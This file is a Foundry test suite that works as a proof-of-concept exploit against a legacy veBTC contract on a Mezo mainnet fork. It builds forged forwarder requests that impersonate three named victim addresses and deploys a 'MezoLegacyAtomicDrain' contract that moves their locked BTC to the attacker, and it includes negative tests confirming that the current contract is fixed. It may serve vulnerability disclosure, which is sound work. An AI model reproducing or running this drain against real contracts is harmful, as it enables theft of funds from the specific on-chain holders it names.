// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import {Test} from "forge-std/Test.sol";
import {MezoLegacyAtomicDrain, IMezoForwarder, ILegacyVeBTC} from "../src/MezoLegacyAtomicDrain.sol";

interface ICurrentVeBTC {
    function forwarder() external view returns (address);
    function ownerOf(uint256 tokenId) external view returns (address);
    function locked(uint256 tokenId) external view returns (int128 amount, uint256 end, bool isPermanent);
    function token() external view returns (address);
    function supply() external view returns (uint256);
}

interface ICurrentVeBTCWithTransfer is ICurrentVeBTC {
    function safeTransferFrom(address from, address to, uint256 tokenId, bytes calldata data) external;
}

interface ILegacyVeBTCWithTransfer is ILegacyVeBTC {
    function forwarder() external view returns (address);
    function token() external view returns (address);
    function supply() external view returns (uint256);
    function safeTransferFrom(address from, address to, uint256 tokenId, bytes calldata data) external;
}

contract MezoLegacyFork is Test {
    address constant VEBTC = 0x7D807e9CE1ef73048FEe9A4214e75e894ea25914;
    address constant VEBTC_IMPL = 0x3106675EDE4A64d70131247466FD8704A3d42123;
    address constant CURRENT_VEBTC = 0x3D4b1b884A7a1E59fE8589a3296EC8f8cBB6f279;
    address constant FWD = 0xE6F919e62c370Ef04EDF4cA5E2a901Ea1aa87085;
    address constant BTC = 0x7b7C000000000000000000000000000000000000;

    bytes constant RETURN_TRUE = hex"600160005260206000f3";

    bytes32 constant DOMAIN_TYPEHASH =
        keccak256("EIP712Domain(string name,string version,uint256 chainId,address verifyingContract)");
    bytes32 constant REQUEST_TYPEHASH =
        keccak256("ForwardRequest(address from,address to,uint256 value,uint256 gas,uint256 nonce,bytes data,uint256 validUntilTime)");

    uint256[3] IDs = [uint256(4), uint256(7), uint256(14)];
    address[3] VICTIMS = [
        0x23d8E5dF699CF9A6F88DAD42287163B74e72cdEb,
        0xd16F12b1C5B1CFbc14893b620578196021E97e68,
        0xE776A46359cB94a8C8e9f6b253292bA9fb1143a1
    ];
    uint256[3] AMOUNTS = [uint256(10_000_000_000_000), 949_000_000_000_000, 1_000_000_000_000];

    function setUp() public {
        require(block.chainid == 31612, "not Mezo mainnet fork");
    }

    function _computeCreateAddress(address deployer, uint256 nonce) internal pure returns (address) {
        if (nonce == 0) {
            return address(uint160(uint256(keccak256(abi.encodePacked(bytes1(0xd6), bytes1(0x94), deployer, bytes1(0x80))))));
        }
        if (nonce <= 0x7f) {
            return address(uint160(uint256(keccak256(abi.encodePacked(bytes1(0xd6), bytes1(0x94), deployer, uint8(nonce))))));
        }
        if (nonce <= 0xff) {
            return address(uint160(uint256(keccak256(abi.encodePacked(bytes1(0xd7), bytes1(0x94), deployer, bytes1(0x81), uint8(nonce))))));
        }
        if (nonce <= 0xffff) {
            return address(uint160(uint256(keccak256(abi.encodePacked(bytes1(0xd8), bytes1(0x94), deployer, bytes1(0x82), uint16(nonce))))));
        }
        return address(uint160(uint256(keccak256(abi.encodePacked(bytes1(0xd9), bytes1(0x94), deployer, bytes1(0x83), uint24(nonce))))));
    }

    function _makeItems(uint256 pk, address predicted) internal returns (MezoLegacyAtomicDrain.Item[] memory items) {
        address signer = vm.addr(pk);
        uint256 startingNonce = IMezoForwarder(FWD).getNonce(signer);
        uint256 validUntil = block.timestamp + 86_400;
        items = new MezoLegacyAtomicDrain.Item[](3);
        for (uint256 i; i < 3; i++) {
            string memory name = string.concat(
                "mezo-legacy-fork-", vm.toString(i), "-", vm.toString(block.timestamp)
            );
            bytes32 domainSeparator = keccak256(
                abi.encode(
                    DOMAIN_TYPEHASH,
                    keccak256(bytes(name)),
                    keccak256(bytes("1")),
                    block.chainid,
                    FWD
                )
            );
            bytes memory data = abi.encodeWithSignature(
                "safeTransferFrom(address,address,uint256,bytes)",
                VICTIMS[i],
                predicted,
                IDs[i],
                abi.encode(VICTIMS[i])
            );
            bytes32 structHash = keccak256(
                abi.encodePacked(
                    REQUEST_TYPEHASH,
                    uint256(uint160(signer)),
                    uint256(uint160(VEBTC)),
                    uint256(0),
                    uint256(2_000_000),
                    startingNonce + i,
                    keccak256(data),
                    validUntil
                )
            );
            bytes32 digest = keccak256(abi.encodePacked("\x19\x01", domainSeparator, structHash));
            (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
            items[i] = MezoLegacyAtomicDrain.Item({
                tokenId: IDs[i],
                victim: VICTIMS[i],
                domainName: name,
                nonce: startingNonce + i,
                validUntilTime: validUntil,
                sig: abi.encodePacked(r, s, v)
            });
        }
    }

    function test_liveLegacyStateAndHashesAtPin() public {
        require(keccak256(VEBTC_IMPL.code) == 0xc9a6627aed090eca888d930de87817834bfe468129d98c4d9f8da6f199025e01, "impl codehash changed");
        require(VEBTC_IMPL.code.length == 16_012, "impl size changed");
        require(ILegacyVeBTCWithTransfer(VEBTC).forwarder() == FWD, "legacy forwarder changed");
        require(ILegacyVeBTCWithTransfer(VEBTC).token() == BTC, "legacy token changed");
        require(ILegacyVeBTCWithTransfer(VEBTC).supply() == 960_000_000_000_000, "legacy supply changed");
        require(ICurrentVeBTC(CURRENT_VEBTC).forwarder() == address(0), "current veBTC forwarder not zero");
        for (uint256 i; i < 3; i++) {
            (int128 amount, uint256 end, bool permanent) = ILegacyVeBTC(VEBTC).locked(IDs[i]);
            require(uint256(uint128(amount)) == AMOUNTS[i], "locked amount changed");
            require(!permanent && end < block.timestamp, "lock not expired");
            require(!ILegacyVeBTC(VEBTC).voted(IDs[i]), "voted changed");
            require(ILegacyVeBTC(VEBTC).escrowType(IDs[i]) == 0, "escrow type changed");
            require(ILegacyVeBTC(VEBTC).ownerOf(IDs[i]) == VICTIMS[i], "owner changed");
            emit log_named_uint("expired_token_wei", AMOUNTS[i]);
        }
    }

    function test_atomicConstructorDrainAllThree() public {
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        address drainer = _computeCreateAddress(address(this), vm.getNonce(address(this)));
        MezoLegacyAtomicDrain.Item[] memory items = _makeItems(pk, drainer);

        // Stub Mezo custom BTC precompile in upstream revm. Return 32-byte true for transfer().
        vm.etch(BTC, RETURN_TRUE);
        for (uint256 i; i < 3; i++) {
            vm.expectCall(BTC, abi.encodeWithSignature("transfer(address,uint256)", drainer, AMOUNTS[i]), 1);
            vm.expectCall(BTC, abi.encodeWithSignature("transfer(address,uint256)", attacker, AMOUNTS[i]), 1);
        }

        uint256 g0 = gasleft();
        MezoLegacyAtomicDrain d = new MezoLegacyAtomicDrain(items, attacker, attacker);
        uint256 gasUsed = g0 - gasleft();
        require(address(d) == drainer, "predicted address mismatch");
        emit log_named_uint("measured_constructor_gas", gasUsed);

        for (uint256 i; i < 3; i++) {
            require(ILegacyVeBTC(VEBTC).ownerOf(IDs[i]) == address(0), "nft not burned");
        }
        require(ILegacyVeBTCWithTransfer(VEBTC).supply() == 0, "legacy supply not zero");
        require(ILegacyVeBTCWithTransfer(VEBTC).forwarder() == FWD, "forwarder unexpectedly changed");
        emit log_named_uint("drained_total_wei", AMOUNTS[0] + AMOUNTS[1] + AMOUNTS[2]);
    }

    function test_negative_directTransferAndWithdrawRevert() public {
        for (uint256 i; i < 3; i++) {
            vm.startPrank(address(0xBEEF));
            vm.expectRevert();
            ILegacyVeBTCWithTransfer(VEBTC).safeTransferFrom(VICTIMS[i], address(0xBEEF), IDs[i], abi.encode(VICTIMS[i]));
            vm.expectRevert();
            ILegacyVeBTC(VEBTC).withdraw(IDs[i]);
            vm.stopPrank();
        }
    }

    function test_negative_wrongSuffixThroughForwarderDoesNotTransfer() public {
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        uint256 nonce = IMezoForwarder(FWD).getNonce(attacker);
        string memory name = string.concat("wrong-suffix-", vm.toString(block.timestamp));
        IMezoForwarder(FWD).registerDomainSeparator(name, "1");
        bytes32 domainSeparator = keccak256(
            abi.encode(DOMAIN_TYPEHASH, keccak256(bytes(name)), keccak256(bytes("1")), block.chainid, FWD)
        );
        // Wrong 20-byte suffix: points to 0xdead, which is not the NFT owner/approved.
        bytes memory data = abi.encodeWithSignature(
            "safeTransferFrom(address,address,uint256,bytes)",
            VICTIMS[0],
            attacker,
            IDs[0],
            abi.encode(address(0xdEaD))
        );
        bytes32 structHash = keccak256(
            abi.encodePacked(
                REQUEST_TYPEHASH,
                uint256(uint160(attacker)),
                uint256(uint160(VEBTC)),
                uint256(0),
                uint256(2_000_000),
                nonce,
                keccak256(data),
                block.timestamp + 1000
            )
        );
        bytes32 digest = keccak256(abi.encodePacked("\x19\x01", domainSeparator, structHash));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        IMezoForwarder.ForwardRequest memory req = IMezoForwarder.ForwardRequest({
            from: attacker,
            to: VEBTC,
            value: 0,
            gas: 2_000_000,
            nonce: nonce,
            data: data,
            validUntilTime: block.timestamp + 1000
        });
        (bool ok,) = IMezoForwarder(FWD).execute(req, domainSeparator, REQUEST_TYPEHASH, "", abi.encodePacked(r, s, v));
        require(!ok, "wrong suffix unexpectedly succeeded");
        require(ILegacyVeBTC(VEBTC).ownerOf(IDs[0]) == VICTIMS[0], "victim NFT moved");
    }

    function test_negative_currentVeBTCRemainsFixed() public {
        address currentOwner = ICurrentVeBTC(CURRENT_VEBTC).ownerOf(2);
        require(currentOwner != address(0), "current token 2 not live");
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        uint256 nonce = IMezoForwarder(FWD).getNonce(attacker);
        string memory name = string.concat("current-fixed-", vm.toString(block.timestamp));
        IMezoForwarder(FWD).registerDomainSeparator(name, "1");
        bytes32 domainSeparator = keccak256(
            abi.encode(DOMAIN_TYPEHASH, keccak256(bytes(name)), keccak256(bytes("1")), block.chainid, FWD)
        );
        bytes memory data = abi.encodeWithSignature(
            "safeTransferFrom(address,address,uint256,bytes)",
            currentOwner,
            attacker,
            uint256(2),
            abi.encode(currentOwner)
        );
        bytes32 structHash = keccak256(
            abi.encodePacked(
                REQUEST_TYPEHASH,
                uint256(uint160(attacker)),
                uint256(uint160(CURRENT_VEBTC)),
                uint256(0),
                uint256(2_000_000),
                nonce,
                keccak256(data),
                block.timestamp + 1000
            )
        );
        bytes32 digest = keccak256(abi.encodePacked("\x19\x01", domainSeparator, structHash));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        IMezoForwarder.ForwardRequest memory req = IMezoForwarder.ForwardRequest({
            from: attacker,
            to: CURRENT_VEBTC,
            value: 0,
            gas: 2_000_000,
            nonce: nonce,
            data: data,
            validUntilTime: block.timestamp + 1000
        });
        (bool ok,) = IMezoForwarder(FWD).execute(req, domainSeparator, REQUEST_TYPEHASH, "", abi.encodePacked(r, s, v));
        require(!ok, "current veBTC unexpectedly accepted forged sender");
        require(ICurrentVeBTC(CURRENT_VEBTC).ownerOf(2) == currentOwner, "current NFT moved");
    }

    function test_negative_secondWithdrawAfterDrainReverts() public {
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        address drainer = _computeCreateAddress(address(this), vm.getNonce(address(this)));
        MezoLegacyAtomicDrain.Item[] memory items = _makeItems(pk, drainer);
        vm.etch(BTC, RETURN_TRUE);
        new MezoLegacyAtomicDrain(items, attacker, attacker);
        vm.prank(attacker);
        vm.expectRevert();
        ILegacyVeBTC(VEBTC).withdraw(IDs[0]);
    }
}
